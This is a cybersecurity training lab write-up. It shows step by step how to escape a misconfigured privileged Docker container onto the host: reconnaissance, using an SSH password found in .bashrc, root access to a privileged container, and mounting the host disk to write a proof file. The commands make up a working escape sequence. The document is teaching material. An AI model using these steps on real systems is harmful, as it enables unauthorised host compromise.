# Docker Evasion Lab

> Red Team exercise demonstrating container escape techniques  
> Jedha Cybersecurity Training Program | February 2026

##  Objective

Escape from a compromised Docker container (`webapp`) to the host system (Kali Linux) by exploiting a misconfigured privileged container.

## 🔍 Attack Steps

### Step 1: Reconnaissance (inside `webapp` container)

```bash
# Distribution
cat /etc/os-release          # → alpine

# Running process
ps aux                       # → python3 server.py

# Capabilities (none!)
capsh --print                # → Current: =
```
### Step 2: Discover the privileged container
```bash
# Read the Python server code
cat /home/user/webapp/server.py

# Output contains:
# "Admin access restricted. Use privileged-service machine."
```
### Step 3: Find SSH service and credentials
```bash
# Scan ports
nmap privileged-service      # → 22/tcp open ssh

# Find password
cat ~/.bashrc
# Output:
# alias adminssh='ssh root@privileged-service'
# Note: password is weakpassword
```
### Step 4: Lateral movement
```bash
ssh root@privileged-service
# Password: weakpassword
```
### Step 5: Escape to host
```bash
# Verify root access
id                           # → uid=0(root)

# List host disks
fdisk -l                     # → /dev/sda1 (38.2G)

# Mount host filesystem
mkdir /host
mount /dev/sda1 /host

# Create proof file on host desktop
echo "PWNED - $(date)" > /host/home/pereyra/Desktop/ESCAPED.txt
```
# Why this works:
The container was started with --privileged, which gives it access to host devices (/dev/sda1).
By mounting the host's disk, we bypass Docker's filesystem isolation completely.

### Step 6: Proof of compromise (final verification)
```bash
# Create a file directly on the host's desktop
echo "PWNED - $(date)" > /host/home/pereyra/Desktop/ESCAPED.txt

# Exit both containers
exit    # Exit privileged-service
exit    # Exit webapp
```
# Success! The file was created from inside a container but appears on the real host desktop.
This proves we fully escaped Docker's isolation and gained access to the host system.

© 2026 Pereyra Damian | Jedha Cybersecurity Training
